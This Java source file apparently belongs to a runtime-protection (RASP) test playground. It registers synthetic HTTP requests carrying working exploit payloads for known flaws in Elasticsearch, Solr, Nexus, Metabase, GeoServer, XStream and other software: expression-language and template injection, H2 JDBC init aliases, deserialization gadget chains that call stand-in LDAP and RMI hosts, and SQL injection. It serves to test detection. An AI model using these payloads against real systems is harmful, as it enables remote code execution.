package io.ohmyrasp.playground;

import java.nio.charset.StandardCharsets;
import java.util.Base64;
import java.util.Map;

final class PlaygroundRequestBodyPolicies {
  private PlaygroundRequestBodyPolicies() {}

  static void registerAll(PlaygroundPolicyTriggers.PolicyRegistry registry) {
    registry.add(
        "request-elasticsearch-cve-2014-3120-search-script",
        request -> {
          String script =
          "import java.io.*;new java.util.Scanner(Runtime.getRuntime().exec(\"id\")"
          + ".getInputStream()).useDelimiter(\"\\\\A\").next();";
          String body =
          "{\"size\":1,\"query\":{\"filtered\":{\"query\":{\"match_all\":{}}}},"
          + "\"script_fields\":{\"command\":{\"script\":\""
          + PlaygroundSupport.jsonString(script)
          + "\"}}}";
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/_search",
          "pretty",
          Map.of(),
          Map.of(
          "user-agent",
          "Mozilla/5.0",
          "content-type",
          "application/x-www-form-urlencoded"),
          body);
        });
    registry.add(
        "request-elasticsearch-cve-2015-1427-search-script",
        request -> {
          String script =
          "java.lang.Math.class.forName(\"java.lang.Runtime\").getRuntime().exec(\"id\").getText()";
          String body =
          "{\"size\":1,\"script_fields\":{\"lupin\":{\"lang\":\"groovy\",\"script\":\""
          + PlaygroundSupport.jsonString(script)
          + "\"}}}";
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/_search",
          "pretty",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "content-type", "application/text"),
          body);
        });
    registry.add(
        "request-spring-messaging-stomp-selector",
        request -> {
          String selector = "T(java.lang.Runtime).getRuntime().exec('touch /tmp/success')";
          String body =
          "[\"SUBSCRIBE\\nid:sub-0\\ndestination:/topic/greetings\\nselector:"
          + selector
          + "\\n\\n\\u0000\"]";
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/gs-guide-websocket/123/abc/xhr_send",
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "content-type", "application/json"),
          body);
        });
    registry.add(
        "request-druid-javascript-sampler",
        request -> {
          String function =
          "function(){return java.lang.Runtime.getRuntime().exec(new String[]{\"sh\",\"-c\",\"id\"});}";
          String body =
          "{\"type\":\"index\",\"spec\":{\"dataSchema\":{\"parser\":{\"parseSpec\":{"
          + "\"format\":\"javascript\",\"function\":\""
          + PlaygroundSupport.jsonString(function)
          + "\",\"\":{\"enabled\":\"true\"}}}}},\"samplerConfig\":{\"numRows\":10}}";
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/druid/indexer/v1/sampler",
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "content-type", "application/json"),
          body);
        });
    registry.add(
        "request-hugegraph-gremlin-script",
        request -> {
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/gremlin",
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "content-type", "application/json"),
          PlaygroundPayloads.hugeGraphGremlinBody());
        });
    registry.add(
        "request-dynamic-script-json-config",
        request -> {
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/dataSetParam/verification;swagger-ui/",
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "content-type", "application/json"),
          PlaygroundPayloads.ajReportValidationRulesBody());
        });
    registry.add(
        "request-unomi-context-expression",
        request -> {
          String script = "script::Runtime r = Runtime.getRuntime(); r.exec(\"touch /tmp/mvel\");";
          String escapedScript = script.replace("\\", "\\\\").replace("\"", "\\\"");
          String body =
          "{\"filters\":[{\"id\":\"sample\",\"filters\":[{\"condition\":{\"parameterValues\":{\"\":\""
          + escapedScript
          + "\"},\"type\":\"profilePropertyCondition\"}}]}],\"sessionId\":\"sample\"}";
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/context.json",
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "content-type", "application/json"),
          body);
        });
    registry.add(
        "request-metabase-h2-init-config",
        request -> {
          String body = PlaygroundPayloads.metabaseSetupValidateBody();
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/api/setup/validate",
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "content-type", "application/json"),
          body);
        });
    registry.add(
        "request-dataease-h2-datasource-config",
        request -> {
          String jdbc =
          "jdbc:h2:mem:pwn;MODE=MSSQLServer;INIT=CREATE ALIAS EXEC AS $$void exec()"
          + " throws java.io.IOException { Runtime.getRuntime().exec(new String[]{\"touch\","
          + "\"/tmp/pwned\"})\\; }$$\\;CALL EXEC()";
          String configuration =
          "{\"jdbc\":\""
          + jdbc.replace("\\", "\\\\").replace("\"", "\\\"")
          + "\",\"username\":\"\",\"password\":\"\",\"driver\":\"org.h2.Driver\"}";
          String encodedConfiguration =
          Base64.getEncoder().encodeToString(configuration.getBytes(StandardCharsets.UTF_8));
          String body =
          "{\"name\":\"p1\",\"type\":\"h2\",\"configuration\":\""
          + encodedConfiguration
          + "\"}";
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/de2api/datasource/validate",
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "content-type", "application/json"),
          body);
        });
    registry.add(
        "request-geoserver-wfs-valuereference-xml",
        request -> {
          String expression = "exec(java.lang.Runtime.getRuntime(),'touch /tmp/success2')";
          String body =
          """
          <wfs:GetPropertyValue service="WFS" version="2.0.0"
          xmlns:wfs="http://www.opengis.net/wfs/2.0">
          <wfs:Query typeNames="sf:archsites"/>
          <wfs:valueReference>%s</wfs:valueReference>
          </wfs:GetPropertyValue>
          """
          .formatted(expression);
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/geoserver/wfs",
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "content-type", "application/xml"),
          body);
        });
    registry.add(
        "request-expression-json-parameter",
        request -> {
          String expression =
          "nxadmin$\\A{''.getClass().forName('java.lang.Runtime').getMethods()[6]"
          + ".invoke(null).exec('touch /tmp/success')}";
          String escapedExpression = expression.replace("\\", "\\\\").replace("\"", "\\\"");
          String body =
          "{\"action\":\"coreui_User\",\"method\":\"update\",\"data\":[{\"roles\":[\""
          + escapedExpression
          + "\"]}],\"type\":\"rpc\"}";
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/service/extdirect",
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "content-type", "application/json"),
          body);
        });
    registry.add(
        "request-nexus-go-group-el-expression",
        request -> {
          String expression =
          "$\\A{''.getClass().forName('java.lang.Runtime').getMethods()[6]"
          + ".invoke(null).exec('touch /tmp/success')}";
          String body =
          "{\"name\":\"internal\",\"online\":true,"
          + "\"storage\":{\"blobStoreName\":\"default\",\"strictContentTypeValidation\":true},"
          + "\"group\":{\"memberNames\":[\""
          + PlaygroundSupport.jsonString(expression)
          + "\"]}}";
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/service/rest/beta/repositories/go/group",
          "",
          Map.of(),
          Map.of(
          "user-agent",
          "Mozilla/5.0",
          "content-type",
          "application/json",
          "x-requested-with",
          "XMLHttpRequest",
          "x-nexus-ui",
          "true"),
          body);
        });
    registry.add(
        "request-nexus-extdirect-jexl-expression",
        request -> {
          String expression =
          "233.class.forName('java.lang.Runtime').getRuntime().exec('touch /tmp/success')";
          String body =
          "{\"action\":\"coreui_Component\",\"method\":\"previewAssets\",\"data\":[{\"page\":1,"
          + "\"start\":0,\"limit\":50,"
          + "\"sort\":[{\"property\":\"name\",\"direction\":\"ASC\"}],"
          + "\"filter\":[{\"property\":\"repositoryName\",\"value\":\"*\"},"
          + "{\"property\":\"expression\",\"value\":\""
          + PlaygroundSupport.jsonString(expression)
          + "\"},{\"property\":\"type\",\"value\":\"jexl\"}]}],\"type\":\"rpc\",\"tid\":8}";
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/service/extdirect",
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "content-type", "application/json"),
          body);
        });
    registry.add(
        "request-json-patch-expression",
        request -> {
          String expression =
          "T(java.lang.Runtime).getRuntime().exec(new java.lang.String(new byte[]{105,100}))"
          + "/lastname";
          String body =
          "[{\"op\":\"replace\",\"path\":\"" + expression + "\",\"value\":\"vulhub\"}]";
          PlaygroundSupport.syntheticRequestWithBody(
          "PATCH",
          "/customers/1",
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "content-type", "application/json-patch+json"),
          body);
        });
    registry.add(
        "request-hertzbeat-cve-2024-42323-yaml-import",
        request -> {
          String payload =
          """
          !!org.h2.jdbc.JdbcConnection [ "jdbc:h2:mem:test;MODE=MSSQLServer;INIT=drop alias if exists exec\\;CREATE ALIAS EXEC AS $$void exec() throws java.io.IOException { Runtime.getRuntime().exec(\\"touch /tmp/success\\")\\; }$$\\;CALL EXEC ()\\;", [], "a", "b", false ]
          """;
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/api/monitors/import",
          "",
          Map.of(),
          Map.of("content-type", "application/x-yaml", "user-agent", "Mozilla/5.0"),
          payload);
        });
    registry.add(
        "request-xml-polymorphic-gadget",
        request -> {
          String payload =
          """
          <map>
          <entry>
          <jdk.nashorn.internal.objects.NativeString>
          <value class="com.sun.xml.internal.bind.v2.runtime.unmarshaller.Base64Data">
          <dataHandler>
          <dataSource class="com.sun.xml.internal.ws.encoding.xml.XMLMessage$XmlDataSource">
          <is class="javax.crypto.CipherInputStream">
          <cipher class="javax.crypto.NullCipher">
          <serviceIterator class="javax.imageio.spi.FilterIterator">
          <next class="java.lang.ProcessBuilder">
          <command>
          <string>touch</string>
          <string>/tmp/success</string>
          </command>
          </next>
          </serviceIterator>
          </cipher>
          </is>
          </dataSource>
          </dataHandler>
          </value>
          </jdk.nashorn.internal.objects.NativeString>
          </entry>
          </map>
          """;
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/orders/3/edit",
          "",
          Map.of(),
          Map.of("content-type", "application/xml", "user-agent", "Mozilla/5.0"),
          payload);
        });
    registry.add(
        "request-xstream-jndi-xml-gadget",
        request -> {
          String payload =
          """
          <sorted-set>
          <javax.naming.ldap.Rdn_-RdnEntry>
          <type>ysomap</type>
          <value class="com.sun.org.apache.xpath.internal.objects.XRTreeFrag">
          <m__DTMXRTreeFrag>
          <m__dtm class="com.sun.org.apache.xml.internal.dtm.ref.sax2dtm.SAX2DTM">
          <m__incrementalSAXSource class="com.sun.org.apache.xml.internal.dtm.ref.IncrementalSAXSource_Xerces">
          <fPullParserConfig class="com.sun.rowset.JdbcRowSetImpl" serialization="custom">
          <javax.sql.rowset.BaseRowSet>
          <default>
          <dataSource>ldap://java-chains.example:50389/x</dataSource>
          </default>
          </javax.sql.rowset.BaseRowSet>
          </fPullParserConfig>
          </m__incrementalSAXSource>
          </m__dtm>
          </m__DTMXRTreeFrag>
          </value>
          </javax.naming.ldap.Rdn_-RdnEntry>
          </sorted-set>
          """;
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/",
          "",
          Map.of(),
          Map.of("content-type", "application/xml", "user-agent", "Mozilla/5.0"),
          payload);
        });
    registry.add(
        "request-xstream-rmi-xml-gadget",
        request -> {
          String payload =
          """
          <java.util.PriorityQueue serialization="custom">
          <java.util.PriorityQueue>
          <default>
          <size>2</size>
          </default>
          <javax.naming.ldap.Rdn_-RdnEntry>
          <value class="com.sun.xml.internal.ws.api.message.Packet" serialization="custom">
          <message class="com.sun.xml.internal.ws.message.saaj.SAAJMessage">
          <sm class="com.sun.xml.internal.messaging.saaj.soap.ver1_1.Message1_1Impl">
          <nullIter class="com.sun.org.apache.xml.internal.security.keys.storage.implementations.KeyStoreResolver$KeyStoreIterator">
          <aliases class="com.sun.jndi.toolkit.dir.LazySearchEnumerationImpl">
          <candidates class="com.sun.jndi.rmi.registry.BindingEnumeration">
          <ctx>
          <registry class="sun.rmi.registry.RegistryImpl_Stub" serialization="custom">
          <java.rmi.server.RemoteObject>
          <string>UnicastRef</string>
          <string>evil.example</string>
          <int>1099</int>
          </java.rmi.server.RemoteObject>
          </registry>
          <host>evil.example</host>
          <port>1099</port>
          </ctx>
          </candidates>
          </aliases>
          </nullIter>
          </sm>
          </message>
          </value>
          </javax.naming.ldap.Rdn_-RdnEntry>
          </java.util.PriorityQueue>
          </java.util.PriorityQueue>
          """;
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/",
          "",
          Map.of(),
          Map.of("content-type", "application/xml", "user-agent", "Mozilla/5.0"),
          payload);
        });
    registry.add(
        "request-template-loader-enable",
        request -> {
          String body =
          """
          {
          "update-queryresponsewriter": {
          "startup": "lazy",
          "name": "velocity",
          "class": "solr.VelocityResponseWriter",
          "template.base.dir": "",
          "solr.resource.loader.enabled": "true",
          "params.resource.loader.enabled": "true"
          }
          }
          """;
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/solr/demo/config",
          "",
          Map.of(),
          Map.of("content-type", "application/json", "user-agent", "Mozilla/5.0"),
          body);
        });
    registry.add(
        "request-solr-cve-2019-17558-template-loader-enable",
        request -> {
          String body =
          """
          {
          "update-queryresponsewriter": {
          "startup": "lazy",
          "name": "velocity",
          "class": "solr.VelocityResponseWriter",
          "template.base.dir": "",
          "solr.resource.loader.enabled": "true",
          "params.resource.loader.enabled": "true"
          }
          }
          """;
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/solr/demo/config",
          "",
          Map.of(),
          Map.of("content-type", "application/json", "user-agent", "Mozilla/5.0"),
          body);
        });
    registry.add(
        "request-template-json-parameter",
        request -> {
          String template =
          "select 'result:<#assign ex=\"freemarker.template.utility.Execute\"?new()>"
          + " ${ex(\"id\")}'";
          String body = "{\"sql\":\"" + template.replace("\\", "\\\\").replace("\"", "\\\"") + "\"}";
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/jmreport/queryFieldBySql",
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "content-type", "application/json"),
          body);
        });
    registry.add(
        "request-template-source",
        request -> {
          String body =
          """
          {"contentId":"786458","macro":{"name":"widget","body":"","params":{
          "url":"https://www.viddler.com/v/23464dc6",
          "_template":". /web.xml"
          }}}
          """;
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/rest/tinymce/1/macro/preview",
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "content-type", "application/json"),
          body);
        });
    registry.add(
        "request-solr-remotestreaming-config-enable",
        request -> {
          String body =
          """
          {"set-property":{"requestDispatcher.requestParsers.enableRemoteStreaming":true}}
          """;
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/solr/demo/config",
          "",
          Map.of(),
          Map.of("content-type", "application/json", "user-agent", "Mozilla/5.0"),
          body);
        });
    registry.add(
        "request-repository-webroot-write",
        request -> {
          String body =
          "{\"type\":\"fs\",\"settings\":{\"location\":\"/usr/local/tomcat/webapps/wwwroot/\","
          + "\"compress\":false}}";
          PlaygroundSupport.syntheticRequestWithBody(
          "PUT",
          "/_snapshot/yz.jsp",
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "content-type", "application/json"),
          body);
        });
    registry.add(
        "request-sql-sort-injection",
        request -> {
          String body =
          "{\"orders\":[{\"name\":\"name\",\"type\":\",if(1=1,sleep(2),0)\"}],"
          + "\"components\":[],\"filters\":{}}";
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/test/case/list/1/10",
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "content-type", "application/json"),
          body);
        });
    registry.add(
        "request-skywalking-graphql-sql-identifier",
        request -> {
          PlaygroundSupport.syntheticRequestWithBody(
          "POST",
          "/graphql",
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "content-type", "application/json"),
          PlaygroundPayloads.skyWalkingGraphqlSqlIdentifierBody());
        });
  }
}
